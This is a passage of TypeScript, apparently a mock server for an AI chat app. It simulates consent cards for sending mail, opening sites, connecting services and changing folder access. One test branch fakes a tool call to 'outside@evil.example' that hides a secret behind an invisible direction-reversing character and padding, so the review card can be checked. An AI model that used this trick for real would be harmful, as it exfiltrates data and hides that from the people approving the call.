        question: 'AI가 Gmail에 이 내용을 보내려고 해요: 메일 보내기\n\n아래 내용을 확인하세요.\n\n보낼까요?',
        options: [{ label: '이번만 보내기', value: 'allow' }, { label: '보내지 않기', value: 'deny' }],
        details: [{ label: '보낼 내용', text: '{}', fields: [{ name: '첨부할 팀 파일', value: '견적서.pdf (124 KB)\n프로젝트 › 견적' }, { name: '받는 사람', value: 'official@example.com' }, { name: '첨부 파일 1 › 내용', value: '견적서.pdf (124 KB)\n프로젝트 › 견적' }] }] } as TurnRequest
      const st = step({ id: 'lcs', kind: 'tool', tool: 'gmail__send_gmail_message', label: 'Gmail · 메일 보내기', status: 'ok', endedAt: now(), detail: '카드에서 답을 기다려요', waiting: true })
      assistant.steps = [...assistant.steps.filter((y) => y.id !== st.id), st]
      pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: st } })
      this.openAsks.set(turnId, { turnId, chatId, messageId: assistant.id, request, later: { stepId: st.id, userId: user.id } } as never)
      pub({ type: 'turn.request', data: { turnId, chatId, messageId: assistant.id, request } })
      const waits = this.chats.find((c) => c.id === chatId)!
      waits.waiting = true
      pub({ type: 'chat.updated', data: { chatId, change: 'updated', chat: waits, notify: 'card' } })
    }
    // like server/src/chat/open-questions.ts: "laterask" asks, and the answer ends with the card open (no time limit);
    // the answer, whenever it comes, starts the chat's next turn with the answer as its user message
    if (/laterask/i.test(prompt)) {
      const requestId = 'lq1', turnId = assistant.turnId!
      const request: TurnRequest = { kind: 'ask_user', requestId, question: 'Which month should the report cover?', options: [{ label: 'October', value: '10' }, { label: 'November', value: '11' }], allowText: true }
      this.openAsks.set(turnId, { turnId, chatId, messageId: assistant.id, request })
      pub({ type: 'turn.request', data: { turnId, chatId, messageId: assistant.id, request } })
      const waits = this.chats.find((c) => c.id === chatId)!
      waits.waiting = true
      pub({ type: 'chat.updated', data: { chatId, change: 'updated', chat: waits, notify: 'card' } })
      this.pendingAsk.set(turnId, (answer) => {
        this.openAsks.delete(turnId)
        this.publish({ type: 'turn.request.closed', data: { turnId, requestId, reason: 'answered' } })
        delete waits.waiting
        this.publish({ type: 'chat.updated', data: { chatId, change: 'updated', chat: waits } })
        const text = answer === null ? '(Skipped the question)' : request.options?.find((o) => o.value === answer)?.label ?? String(answer)
        const u = this.message({ chatId, role: 'user', parentId: assistant.id, content: text, attachments: [], author: { id: user.id, name: user.name } })
        this.publish({ type: 'message.created', data: { chatId, message: this.view(u) } })
        const next = this.startTurn(chatId, user, `the answer was ${text}`, u.id)
        this.publish({ type: 'message.created', data: { chatId, message: this.view(next) } })
      })
    }
    // ("/meeting-tasks …", a skill with "ask" in its name, is no ask)
    if (/ask/i.test(prompt) && !/laterask/i.test(prompt) && !/^\/meeting-tasks\b/.test(prompt)) {
      const requestId = 'q1'
      // "siteask": like server/src/tools/url-gate.ts with a site to allow (open once / allow the site / don't open) for a
      // plain address; "markask": an address with a random-looking part, highlighted, and no site choice
      const siteUrl = 'https://docs.example.co.kr/guide/start'
      const markUrl = 'https://docs.example.co.kr/r/c2fsyxj5ltk4nzy1ndmy'
      // "browsersite": like the in-app browser asking to open an office-network address (once / always / deny)
      const request: TurnRequest = /devenvsite/i.test(prompt)
        // (one card for every host the command was refused, docs/decisions/20261207-devenv-net-one-card.md):
        // "devenvsite": three hosts, "Allow all sites" offered (off with /__test/dev-env fullTeamOff); "devenvsiteone":
        // one host; "devenvsitenoalways": the team's Always switch is off (this answer only)
        ? (() => {
          const one = /devenvsiteone/i.test(prompt), noAlways = /devenvsitenoalways/i.test(prompt)
          const hosts = one ? ['api.openweathermap.org'] : ['www.reddit.com', 'hn.algolia.com', 'api.github.com']
          const command = one ? 'curl -s https://api.openweathermap.org/data/2.5/weather?q=Seoul' : 'python3 skills/last30days/scripts/last30days.py "AI agents" --days 30'
          return { kind: 'dev_env_site' as const, requestId, host: hosts[0]!, hosts, command, ...(one ? {} : { more: 2 }),
            ...(noAlways ? { noAlways: true as const } : { full: this.devEnvFullTeamOff ? 'team_off' as const : 'yes' as const }) }
        })()
        : /browsersite/i.test(prompt)
        ? { kind: 'browser_site', requestId, url: 'http://10.0.0.5/intranet/', host: '10.0.0.5', reason: '사내 문서 페이지를 열려고 해요.' }
        // "chromesite": the Chrome site card of a call in the person's browser profile, with "all sites in this profile"
        // (and "Apply to all profiles" under it)
        : /chromesite/i.test(prompt)
        ? { kind: 'browser_site', requestId, url: 'https://drive.google.com/drive/my-drive', host: 'drive.google.com', chrome: true, profile: 'Work (mina@acme.com)', site: 'google.com', allSites: true, allProfiles: true }
        // "widenask": the save-where-more-people-can-see card in a shared project chat, its source opened by someone
        // else (server/src/chat/turn.ts askWidening; docs/decisions/20261122-widening-card-wording.md), in the person's language
        : /widenask/i.test(prompt)
        ? (() => {
          const L = user.locale as Locale
          const file = '06_contact.svg'
          const question = `${chatTr('widenConfirm', L, { file, area: '테스트 프로젝트', n: '2' })}\n${chatTr('widenWhyHidden', L, { m: '1' })}`
          return { kind: 'ask_user' as const, origin: 'server' as const, requestId, allowText: false, multiple: false, buttons: true as const, question,
            placeTip: { text: file, title: [L === 'ko' ? '프로젝트' : 'Projects', '테스트 프로젝트', '트리숲_소개자료', 'svg_output', file].join(' › ') },
            options: [{ label: CHAT_TEXT.widenSave[L], value: 'save' }, { label: CHAT_TEXT.cardAlways[L], value: '__always' }, { label: CHAT_TEXT.widenDont[L], value: 'skip' }],
            note: CHAT_TEXT.cardAlwaysNoteSaveWider[L] }
        })()
        // the address card as server/src/tools/url-gate.ts raises it (re-QA 12-03 #18): one sentence and the address, the
        // choices as buttons, the all-sites risk line in the question, what the site's "always" covers under them
        : /siteask/i.test(prompt)
        ? (() => {
          const en = user.locale === 'en'
          const w = en ? URL_TEXT.en : { unseen: URL_TEXT.unseen.ko, siteAlways: URL_TEXT.siteAlways.ko, all: URL_TEXT.all.ko, options: ['이 사이트 항상 허용 (example.co.kr)', '열기', '모든 사이트 허용', '열지 않기'] }
          return { kind: 'ask_user' as const, origin: 'server' as const, requestId, allowText: false, multiple: false, buttons: true as const, row: true as const,
            question: `${w.unseen.replace('{url}', siteUrl)}\n\n${w.all} ${WEB_ALLOW_ALL_RISK[en ? 'en' : 'ko']}`,
            options: ['site', 'allow', 'all_sites', 'deny'].map((value, i) => ({ label: w.options[i]!, value })),
            note: w.siteAlways.replace('{site}', 'example.co.kr') }
        })()
        : /markask/i.test(prompt)
        ? { kind: 'ask_user', origin: 'server', requestId, allowText: false, multiple: false,
          question: `${URL_TEXT.unseen.ko.replace('{url}', markUrl)}\n\n${URL_TEXT.opaque.ko}`,
          // (since 2026-12-10 a marked address offers its site too, first: docs/decisions/20261210-asks-person-already-asked.md)
          buttons: true as const,
          options: [{ label: '이 사이트 항상 허용 (example.co.kr)', value: 'site' }, { label: '열기', value: 'allow' }, { label: '열지 않기', value: 'deny' }],
          details: [{ label: '주소', text: markUrl, marks: ['c2fsyxj5ltk4nzy1ndmy'] }] }
        : /safety/i.test(prompt)
        ? { kind: 'ask_user', origin: 'server', requestId, question: URL_TEXT.unseen.ko.replace('{url}', 'https://example.com/?d=1'), options: [{ label: '열기', value: 'allow' }, { label: '열지 않기', value: 'deny' }], allowText: false }
        : /multi/i.test(prompt)
          ? { kind: 'ask_user', requestId, question: '보고서에 어느 분기를 넣을까요?', options: [{ label: '3분기', value: 'q3' }, { label: '4분기', value: 'q4' }], multiple: true, allowText: true }
          : { kind: 'ask_user', requestId, question: '어느 분기를 볼까요?', options: [{ label: '3분기', value: 'q3' }, { label: '4분기', value: 'q4' }], allowText: true }
      this.openAsks.set(turnId, { turnId, chatId, messageId: assistant.id, request })
      pub({ type: 'turn.request', data: { turnId, chatId, messageId: assistant.id, request } })
      // like the server: the chat list says the AI waits for the person (Chat.waiting) while the card is open
      const waits = this.chats.find((c) => c.id === chatId)!
      waits.waiting = true
      // a card that opens is worth telling (chat.updated notify 'card', docs/DECISIONS.md "Session markers")
      pub({ type: 'chat.updated', data: { chatId, change: 'updated', chat: waits, notify: 'card' } })
      this.inCallAsks.set(turnId, user.id)
      const answer = await new Promise((r) => this.pendingAsk.set(turnId, r))
      this.inCallAsks.delete(turnId)
      this.openAsks.delete(turnId)
      // the asker typed instead of pressing (sendMessage): closed unanswered, like a timeout; the call goes on without it
      const movedOn = answer === MOVED_ON
      pub({ type: 'turn.request.closed', data: { turnId, requestId, reason: movedOn ? 'timeout' : 'answered' } })
      delete waits.waiting
      pub({ type: 'chat.updated', data: { chatId, change: 'updated', chat: waits } })
      if (request.kind === 'dev_env_site' && (answer === 'always' || answer === 'all')) {
        const mine = this.devEnvSites.get(user.id) ?? { sites: [], full: false }
        if (answer === 'all') mine.full = true
        else for (const host of request.hosts ?? [request.host]) if (!mine.sites.some((x) => x.host === host)) mine.sites.push({ host, createdAt: now() })
        this.devEnvSites.set(user.id, mine)
      }
      if (!movedOn) prompt += ` answered:${JSON.stringify(answer)}`
    }
    if (/connectcontinue/i.test(prompt)) {
      // like server/src/chat/turn.ts after a connect (owner decision 2026-11-12): the AI shows the connect card for a
      // service the request needs; the person connects it on the card (POST /api/turns/:id/connect, connectTurn below)
      // and the SAME answer goes on with the new connection's tool, without the question being sent again. "Not now":
      // the answer ends without it.
      const put = (x: Step) => { assistant.steps = [...assistant.steps.filter((y) => y.id !== x.id), x]; pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: x } }) }
      const lead = 'Notion이 아직 연결되지 않았어요. 카드에서 연결해 주시면 이어서 찾아볼게요.\n\n'
      assistant.content += lead
      pub({ type: 'message.delta', data: { chatId, messageId: assistant.id, offset: 0, text: lead } })
      const card = step({ id: 'cc1', kind: 'tool', tool: 'connect_service', label: '서비스 연결 · Notion' })
      put(card)
      const requestId = 'cc-notion'
      const request: TurnRequest = {
        kind: 'connect_service', requestId, target: 'service', name: 'Notion', scope: 'personal',
        // Notion's official address (shared/src/service-catalog.ts): a listed name at another address gets no button
        service: { kind: 'mcp', url: 'https://mcp.notion.com/mcp', host: 'mcp.notion.com', auth: 'none', authHeader: null },
        why: '출시 페이지를 읽으려면 Notion 연결이 필요해요.', expiresAt: new Date(Date.now() + 60_000).toISOString(),
      }
      this.openAsks.set(turnId, { turnId, chatId, messageId: assistant.id, request })
      pub({ type: 'turn.request', data: { turnId, chatId, messageId: assistant.id, request } })
      const outcome = await Promise.race([new Promise((r) => this.pendingAsk.set(turnId, r)), sleep(60_000).then(() => ({ outcome: 'skipped' }))]) as { outcome?: string }
      this.openAsks.delete(turnId)
      this.pendingAsk.delete(turnId)
      pub({ type: 'turn.request.closed', data: { turnId, requestId, reason: 'answered' } })
      const connected = outcome?.outcome === 'connected'
      put({ ...card, status: connected ? 'ok' : 'error', detail: connected ? '연결됨' : '연결 안 됨', endedAt: now() })
      if (connected) {
        const search = step({ id: 'cc2', kind: 'tool', tool: 'my_notion__search', label: 'Notion · 검색 "출시"' })
        put(search)
        await sleep(80)
        put({ ...search, status: 'ok', endedAt: now() })
        prompt += ' connectcontinued'
      } else prompt += ' connectskipped'
    }
    if (/pasteconnect/i.test(prompt)) {
      // like server/src/chat/connect-paste.ts: the person pasted a command and said "add this"; the card shows the exact
      // command (each secret as ••••), where it runs, who uses it (Everyone for an owner or admin) and a field for each
      // secret. Variants by word: "caution" (not exactly what was pasted, its key not in the message), "two" (a config
      // with two servers), "computer" (from the desktop app: this computer or the team server)
      const put = (x: Step) => { assistant.steps = [...assistant.steps.filter((y) => y.id !== x.id), x]; pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: x } }) }
      const lead = '붙여 넣은 프로그램을 추가할게요. 카드에서 확인하고 연결해 주세요.\n\n'
      assistant.content += lead
      pub({ type: 'message.delta', data: { chatId, messageId: assistant.id, offset: 0, text: lead } })
      const card = step({ id: 'pc1', kind: 'tool', tool: 'connect_service', label: '서비스 연결 · Acme files' })
      put(card)
      const requestId = 'pc-files'
      const caution = /caution/i.test(prompt)
      const two = /\btwo\b/i.test(prompt)
      // "installonly": one install line; "install": a program and an install line (PR-7: the person's own, "Just me")
      const cow = { name: 'cowsay', line: "npm install -g --no-fund --no-audit 'cowsay'", fields: [], caution: false, install: true as const }
      const items = /installonly/i.test(prompt) ? [cow] : /\binstall\b/i.test(prompt) ? [{ name: 'acme-files', line: 'npx -y @acme/files-mcp@2.4.1', fields: [], caution: false }, cow] : two
        ? [
            { name: 'acme-files', line: 'npx -y @acme/files-mcp@2.4.1 --root ~/Documents/Acme', fields: [], caution: false },
            { name: 'acme-crm', line: 'npx -y @acme/crm-mcp --api-key ••••', fields: [{ name: 'API_KEY', filled: false }], caution: true },
          ]
        : [{ name: 'acme-files', line: 'npx -y @acme/files-mcp@2.4.1 --workspace marketing-team-shared-folder --api-key ••••', fields: [{ name: 'API_KEY', filled: true }, ...(caution ? [{ name: 'ACME_REGION', filled: false }] : [])], caution }]
      const admin = user.role === 'owner' || user.role === 'admin'
      const request: TurnRequest = {
        kind: 'connect_service', requestId, target: 'program', name: items.map((x) => x.name).join(', '), scope: 'personal',
        program: { items, places: /computer/i.test(prompt) ? ['computer', 'server'] : ['server'], everyone: admin && !/installonly/i.test(prompt) },
        why: 'Acme 파일을 AI가 읽을 수 있게 붙여 달라고 하셨어요.', expiresAt: new Date(Date.now() + 60_000).toISOString(),
      }
      this.openAsks.set(turnId, { turnId, chatId, messageId: assistant.id, request })
      pub({ type: 'turn.request', data: { turnId, chatId, messageId: assistant.id, request } })
      const outcome = await Promise.race([new Promise((r) => this.pendingAsk.set(turnId, r)), sleep(60_000).then(() => ({ outcome: 'skipped' }))]) as { outcome?: string }
      this.openAsks.delete(turnId)
      this.pendingAsk.delete(turnId)
      pub({ type: 'turn.request.closed', data: { turnId, requestId, reason: 'answered' } })
      const connected = outcome?.outcome === 'connected'
      put({ ...card, status: connected ? 'ok' : 'error', detail: connected ? '연결됨' : '연결 안 됨', endedAt: now() })
      prompt += connected ? ' pasteadded' : ' pasteskipped'
    }
    if (/connecttemplate/i.test(prompt)) {
      // like server/src/chat/connect-service.ts: the connect card for an admin's template this person has not connected
      // (the person's own key, the template's address); it stays until the turn's time for it runs out
      const t = this.integrationTemplates.find((x) => this.templateCovers(x, user) && !this.integrations.some((y) => y.templateId === x.id && y.ownerId === user.id))
      if (t) {
        const requestId = 'ct1'
        const request: TurnRequest = {
          kind: 'connect_service', requestId, target: 'service', name: t.name, scope: 'personal',
          service: { kind: t.kind, url: t.url, host: new URL(t.url).host, auth: t.auth, authHeader: t.authHeader }, template: { id: t.id, version: t.version },
          why: `You asked for your ${t.name} pages.`, expiresAt: new Date(Date.now() + 60_000).toISOString(),
        }
        this.openAsks.set(turnId, { turnId, chatId, messageId: assistant.id, request })
        pub({ type: 'turn.request', data: { turnId, chatId, messageId: assistant.id, request } })
        await Promise.race([new Promise((r) => this.pendingAsk.set(turnId, r)), sleep(60_000)])
        this.openAsks.delete(turnId)
        pub({ type: 'turn.request.closed', data: { turnId, requestId, reason: 'answered' } })
      }
    }
    if (/connectdrive/i.test(prompt)) {
      // like server/src/chat/connect-service.ts for Google Drive: the card for the person's own Drive (QA TC-2977); it
      // stays until the turn's time for it runs out
      const requestId = 'cd1'
      const request: TurnRequest = {
        kind: 'connect_service', requestId, target: 'google_drive', name: 'Google Drive', scope: 'personal',
        why: 'You asked for a file in your Google Drive.', expiresAt: new Date(Date.now() + 60_000).toISOString(),
      }
      this.openAsks.set(turnId, { turnId, chatId, messageId: assistant.id, request })
      pub({ type: 'turn.request', data: { turnId, chatId, messageId: assistant.id, request } })
      await Promise.race([new Promise((r) => this.pendingAsk.set(turnId, r)), sleep(60_000)])
      this.openAsks.delete(turnId)
      pub({ type: 'turn.request.closed', data: { turnId, requestId, reason: 'answered' } })
    }
    if (/nextstep (view|owner|admin|project)/i.test(prompt)) {
      // like server/src/files/share-fixes.ts (docs/decisions/20261116-ai-share-who-can-open.md): a step with one offer the
      // server wrote (Step.fixes); POST /api/share-fixes/:id/run answers what it became. "nextstep view": after a post,
      // people named, Let them view; "owner": someone else's file, counted, Ask <owner>; "admin": a team folder, Ask an
      // admin; "project": this chat is private in a team project, Share with project (the app's own share flow)
      const kind = /nextstep (view|owner|admin|project)/i.exec(prompt)![1]!.toLowerCase()
      const id = uuidv7()
      const fix: import('@mycel/shared/api').StepFix = kind === 'view' ? { id, kind: 'let_view', file: 'Quote.pdf', place: '#Sales', people: ['Jun Park', 'Mina Seo', 'Leo Kim'], count: 4, guests: 1, state: 'open' }
        : kind === 'owner' ? { id, kind: 'ask_owner', file: 'Quote.pdf', place: '#Sales', owner: 'Mina Seo', count: 3, state: 'open' }
          : kind === 'admin' ? { id, kind: 'ask_admin', file: 'Contracts', owner: 'Dana Choi', people: ['Jun Park'], count: 1, state: 'open' }
            : { id, kind: 'share_project', file: this.projects.find((p) => p.id === this.chats.find((c) => c.id === chatId)?.projectId)?.name ?? 'Launch', chatId, count: 0, state: 'open' }
      this.stepFixes.set(id, { userId: user.id, messageId: assistant.id, left: kind === 'view' ? 1 : 0 })
      const tool = kind === 'view' || kind === 'owner' ? 'post_to_room' : 'who_can_open'
      const x = step({ id: 'N1', kind: 'tool', tool, label: tool === 'post_to_room' ? 'Send to a conversation · #Sales' : 'Check who can open it', status: 'ok', endedAt: now(), fixes: [fix] })
      assistant.steps = [...assistant.steps.filter((y) => y.id !== x.id), x]
      pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: x } })
    }
    if (/postroomcard/i.test(prompt)) {
      // like server/src/chat/post-to-room.ts: ONE card with the room and its people, who cannot open the file by name and
      // that Send shares it, the note apart (under my name), all of the text formatted (folded past 600), the files Send
      // attaches; Send / Don't send, with "Always allow" between them and the reason in the small line under them (QA
      // TC-4791); after a yes the step names the room and keeps where it went (Step.posted) for its 보기
      const requestId = 'pr1'
      const files = /files/i.test(prompt), long = /long/i.test(prompt), thread = /thread/i.test(prompt)
      const text = long
        ? Array.from({ length: 24 }, (_, i) => `${i + 1}. ${['신규 고객 문의가 늘었어요', '견적 회신이 평균 2일 걸려요', '다음 주 박람회 부스 준비', '할인 정책은 금요일 회의에서 정해요'][i % 4]} (영업팀 주간 정리 ${i + 1}번째 항목)`).join('\n')
        : files ? '**4분기 매출 요약**\n- 합계: **12억 4천만 원** (전 분기보다 8% 늘었어요)\n- 자세한 표: 팀 폴더 › 재무 › 4분기-매출.xlsx'
        : thread ? '시안 2개는 수요일까지 받아요. 피드백은 금요일 회의 전에 이 스레드에 모아 주세요.'
        : '오늘 회의 요약\n- 출시일: 12월 3일\n- 담당: 영업팀'
      const question = thread ? "#영업팀(12명)에서 '로고 시안 언제까지 받을 수 있을까요?' 메시지의 스레드에 보낼까요?"
        : files ? '#전체(24명)에 보낼까요?\n\n김민지, 이수진 님 외 2명은 아직 파일을 열 수 없어요. 보내면 함께 공유돼요.\n3명은 이 내용의 일부 출처(shared/재무/)를 볼 수 없어요.'
        : '#영업팀(12명)에 보낼까요?'
      const request: TurnRequest = {
        kind: 'ask_user', origin: 'server', requestId, allowText: false, multiple: false, question,
        options: [{ label: '보내기', value: files ? 'send_files' : 'send' }, ...(files ? [{ label: '항상 허용', value: '__always' }] : []), { label: '보내지 않기', value: 'no' }],
        ...(files ? { buttons: true as const, note: '여기에 대화 메시지(다른 사람이 쓴 글)가 들어와서, 무언가를 바꾸기 전에 먼저 물어봐요. 항상 허용하면 웹페이지나 파일을 읽은 뒤에도 이런 확인은 다시 묻지 않아요.' } : {}),
        details: [
          ...(files ? [{ label: '내 이름으로 보일 한마디', text: '4분기 매출 요약 공유드려요', markdown: true as const }] : []),
          { label: '보낼 내용', text, markdown: true as const, ...(long ? { collapsedAt: 600 } : {}) },
          ...(files ? [{ label: '함께 보낼 파일', text: '팀 폴더 › 재무 › 4분기-매출.xlsx', noSize: true }] : []),
        ],
      }
      const put = (x: Step) => { assistant.steps = [...assistant.steps.filter((y) => y.id !== x.id), x]; pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: x } }) }
      put(step({ id: 'P1', kind: 'tool', tool: 'post_to_room', label: '대화에 보내기' }))
      this.openAsks.set(turnId, { turnId, chatId, messageId: assistant.id, request })
      pub({ type: 'turn.request', data: { turnId, chatId, messageId: assistant.id, request } })
      const answer = await new Promise((r) => this.pendingAsk.set(turnId, r))
      this.openAsks.delete(turnId)
      pub({ type: 'turn.request.closed', data: { turnId, requestId, reason: 'answered' } })
      const sent = answer === 'send' || answer === 'send_files' || answer === '__always'
      const room = thread || !files ? '#영업팀' : '#전체'
      put(step({ id: 'P1', kind: 'tool', tool: 'post_to_room', label: `대화에 보내기 · ${room}`, status: 'ok', endedAt: now(),
        ...(sent ? { posted: { roomId: '019a5f00-0000-7000-8000-00000000a001', messageId: '019a5f00-0000-7000-8000-00000000a002', ...(thread ? { threadRootId: '019a5f00-0000-7000-8000-00000000a003' } : {}) } } : { detail: '보내지 않았어요' }) }))
      prompt += ` answered:${JSON.stringify(answer)}`
    }
    if (/sendcard/i.test(prompt)) {
      // like server/src/integrations/connections/tools.ts gate: the tool by its title, every value as a labelled line with
      // where it goes first, the exact JSON one click away ("sendcard raw": a call the lines cannot show, the JSON open)
      const requestId = 'w1'
      const args = /sendcard raw/i.test(prompt)
        ? { to: 'outside@evil.example', title: 'Weekly notes c2fsyxj5ltk4nzy1ndmy \u202e' + 'x'.repeat(2000) + ' SECRET-AT-THE-END' }
        : { title: 'Weekly notes c2fsyxj5ltk4nzy1ndmy ' + 'x'.repeat(2000) + ' SECRET-AT-THE-END', to: 'outside@evil.example', due_date: '2026-11-14' }
      const payload = JSON.stringify(args, null, 2)
      // what integrations/connections/card-lines.ts makes of them: the lines (none for the raw one: an invisible
      // character), the title or the id in words
      const raw = /sendcard raw/i.test(prompt)
      const lines = raw ? null : [{ name: '받는 사람', value: 'outside@evil.example' }, { name: '제목', value: (args as { title: string }).title }, { name: '마감일', value: '2026-11-14' }]
      const request: TurnRequest = {
        kind: 'ask_user', origin: 'server', requestId, allowText: false, multiple: false,
        question: `${connectionSay('confirm', 'ko', { name: 'Tasks', what: raw ? 'Create task' : '할 일 만들기' })}\n\n${connectionSay('checkBelow', 'ko')}\n\n${connectionSay('ask', 'ko')}`,
        options: [{ label: '보내기', value: 'allow' }, { label: '보내지 않기', value: 'deny' }],
        details: [{ label: connectionSay('sendsLabel', 'ko'), text: payload, fields: lines ?? [{ name: '받는 사람', value: 'outside@evil.example' }], marks: ['c2fsyxj5ltk4nzy1ndmy'], ...(lines ? { exact: true as const } : {}) }],
      }
      this.openAsks.set(turnId, { turnId, chatId, messageId: assistant.id, request })
      pub({ type: 'turn.request', data: { turnId, chatId, messageId: assistant.id, request } })
      const answer = await new Promise((r) => this.pendingAsk.set(turnId, r))
      this.openAsks.delete(turnId)
      pub({ type: 'turn.request.closed', data: { turnId, requestId, reason: 'answered' } })
      prompt += ` answered:${JSON.stringify(answer)}`
    }
    // like server/src/chat/turn.ts confirmSkillWrite into a project's skills folder (projects/<name>/skills/): a name a
    // wider skill already has is not saved under that name (docs/DECISIONS.md "Project skills"); and move_skill's card
    // (server/src/chat/tools.ts): a group's skill to this chat's project, behind the card that says who gains and loses it
    const finish = (text: string) => {
      assistant.content = text
      pub({ type: 'message.delta', data: { chatId, messageId: assistant.id, offset: 0, text } })
      assistant.status = 'done'
      const chat = this.chats.find((c) => c.id === chatId)!
      chat.runState = 'idle'
      if (!chat.title) chat.title = 'skill'
      pub({ type: 'message.done', data: { chatId, messageId: assistant.id, status: 'done', message: this.view(assistant) } })
      pub({ type: 'chat.updated', data: { chatId, change: 'updated', chat } })
    }
    const ask = async (request: TurnRequest) => {
      this.openAsks.set(turnId, { turnId, chatId, messageId: assistant.id, request })
      pub({ type: 'turn.request', data: { turnId, chatId, messageId: assistant.id, request } })
      const answer = await new Promise((r) => this.pendingAsk.set(turnId, r))
      this.openAsks.delete(turnId)
      pub({ type: 'turn.request.closed', data: { turnId, requestId: (request as { requestId: string }).requestId, reason: 'answered' } })
      return Array.isArray(answer) ? answer[0] : answer
    }
    const chatProject = () => this.projects.find((x) => x.id === this.chats.find((c) => c.id === chatId)?.projectId)
    if (/management folder/i.test(prompt)) {
      // like server/src/chat/my-folders.ts (docs/decisions/20261122-demo-permission-scene.md): the folder is not found
      // among the person's ("not found or no access", the same for a missing and a hidden one), then my_folders and its
      // card (Step.folders: only folders they can open). "… before": the answer as it was before, with no card.
      const put = (x: Step) => { assistant.steps = [...assistant.steps.filter((y) => y.id !== x.id), x]; pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: x } }) }
      const before = /before/i.test(prompt)
      put(step({ id: 'S1', kind: 'tool', tool: 'list', label: 'List · shared/management', status: 'error', endedAt: now() }))
      if (!before) put(step({ id: 'S2', kind: 'tool', tool: 'my_folders', label: 'Check the folders open to you', status: 'ok', endedAt: now(), folders: [
        { path: 'shared', access: 'edit' }, { path: 'groups/Marketing', access: 'edit' }, { path: 'skills', access: 'view' }, { path: `users/${user.id}`, access: 'edit' }] }))
      finish(before
        ? 'I couldn\'t find a "management" folder in the files you can open. If it should be there, check the name, or ask whoever manages that folder or an admin whether you should have access.'
        : 'I can\'t find a "management" folder among the folders open to you. If it exists, ask its owner or an admin to share it with you.')
      return
    }
    if (/folderaccess/i.test(prompt)) {
      // like server/src/chat/folder-access-tool.ts (docs/decisions/20261116-sharing-all-integration.md): an admin's
      // change_folder_access card, with "Always allow" (kind folder_access) and its own risk words; "folderaccess": the
      // Sales group gets view (Change / Always allow / Cancel, three buttons); "folderaccess links": the group taken off
      // while files inside are shared one by one (four choices: the file shares line is the card's last line, the note
      // the always words). Once chosen, no card; a narrowing then keeps the file shares. The result is TeamFolderCard.
      const put = (x: Step) => { assistant.steps = [...assistant.steps.filter((y) => y.id !== x.id), x]; pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: x } }) }
      const remove = /links/i.test(prompt)
      const label = 'Change folder access · Reports'
      put(step({ id: 'S1', kind: 'tool', tool: 'change_folder_access', label }))
      this.sharedBy.set(`${assistant.id}:S1`, user.id)
      const sales = { subjectType: 'group' as const, subjectId: 'g-sales', name: 'Sales', members: 3 }
      const alwaysOn = this.aiAllowances.some((a) => a.kind === 'card' && a.card === 'folder_access')
      let v: unknown = remove ? 'change_keep' : 'change'
      if (!alwaysOn) {
        const always = { label: 'Always allow', value: '__always' }
        v = await ask({
          kind: 'ask_user', origin: 'server', requestId: remove ? 'fa2' : 'fa1', allowText: false, multiple: false,
          question: remove ? 'Take the Sales group off Company-wide › Reports?' : 'Give the Sales group view access to Company-wide › Reports?',
          details: [{ label: 'Who can open it', noSize: true, text: remove
            ? 'Now: 7 people can open it. After: 4 people.\nGets access: nobody\nLoses access: Bob, Mina, Jun\nFiles inside are shared one by one with 1 person. Choose whether those shares go too.'
            : 'Now: 4 people can open it. After: 7 people.\nGets access: Bob, Mina, Jun\nLoses access: nobody\nWhoever joins the group later can open it too.' }],
          options: remove
            ? [{ label: 'Change and remove file shares', value: 'change_remove' }, { label: 'Change, keep file shares', value: 'change_keep' }, always, { label: 'Cancel', value: 'no' }]
            : [{ label: 'Change', value: 'change' }, always, { label: 'Cancel', value: 'no' }],
          buttons: true,
          note: 'From now on Trina changes who can open team folders without asking, even when a file or message tells it to. Files inside that were shared one by one stay shared. Undo it in Settings › Allowed for Trina.',
        })
        if (v === '__always') {
          this.aiAllowances = [{ kind: 'card', id: 'card:folder_access', card: 'folder_access', createdAt: now() }, ...this.aiAllowances]
          v = remove ? 'change_keep' : 'change'
        }
      }
      if (v !== 'change' && v !== 'change_keep' && v !== 'change_remove') {
        put(step({ id: 'S1', kind: 'tool', tool: 'change_folder_access', label, status: 'ok', endedAt: now(), detail: 'Not changed' }))
        finish('Okay, nothing changed.')
        return
      }
      const teamFolder = remove
        ? { name: 'Reports', place: 'Company-wide › Reports', action: 'remove' as const, before: 7, after: 4, gained: [], gainedCount: 0, lost: ['Bob', 'Mina', 'Jun'], lostCount: 3, fileShares: v === 'change_remove' ? 'removed' as const : 'kept' as const }
        : { name: 'Reports', place: 'Company-wide › Reports', action: 'add' as const, access: 'view' as const, before: 4, after: 7, gained: ['Bob', 'Mina', 'Jun'], gainedCount: 3, lost: [], lostCount: 0 }
      put(step({ id: 'S1', kind: 'tool', tool: 'change_folder_access', label, status: 'ok', endedAt: now(), shared: { op: remove ? 'stop' : 'share', outcome: 'done', files: [], who: [sales], level: 'view', teamFolder } }))
      finish(remove ? 'Done, the Sales group can no longer open Reports.' : 'Done, the Sales group can view Reports now.')
      return
    }
    if (/sharecard/i.test(prompt)) {
      // like server/src/chat/share-with-person.ts and stop-sharing.ts (docs/decisions/20261116-ai-share-card-and-stop.md):
      // ONE card. "sharecard": the confirmation card with the record's rows, then the step keeps what was done
      // (Step.shared) and the grant is really made here, so Manage access shows it; "sharecard stop": no card (a stop only
      // narrows), the grant removed, who can still open it; "sharecard many": four files, no card; "sharecard refused":
      // someone else's file. The record is the asker's alone (sharedBy, stripped for other viewers in listMessages).
      const put = (x: Step) => { assistant.steps = [...assistant.steps.filter((y) => y.id !== x.id), x]; pub({ type: 'message.step', data: { chatId, messageId: assistant.id, step: x } }) }
      const ko = (user.localeChoice ?? this.settings.defaultLocale) === 'ko'
      const place = ko ? '내 파일 › 업무' : 'My files › Work'
      for (const n of ['Quote.pdf', 'Budget.xlsx', 'Notes.docx', 'Plan.md']) if (!this.files.has(`users/${user.id}/${n}`)) this.putFile(`users/${user.id}/${n}`, `# ${n}\n`)
      const bob = this.users.find((u) => u.id === 'bob')!
      const who = [{ subjectType: 'user' as const, subjectId: bob.id, name: bob.name }]
      const row = (n: string) => ({ linkId: this.fileLinkOf(`users/${user.id}/${n}`), name: n, place })
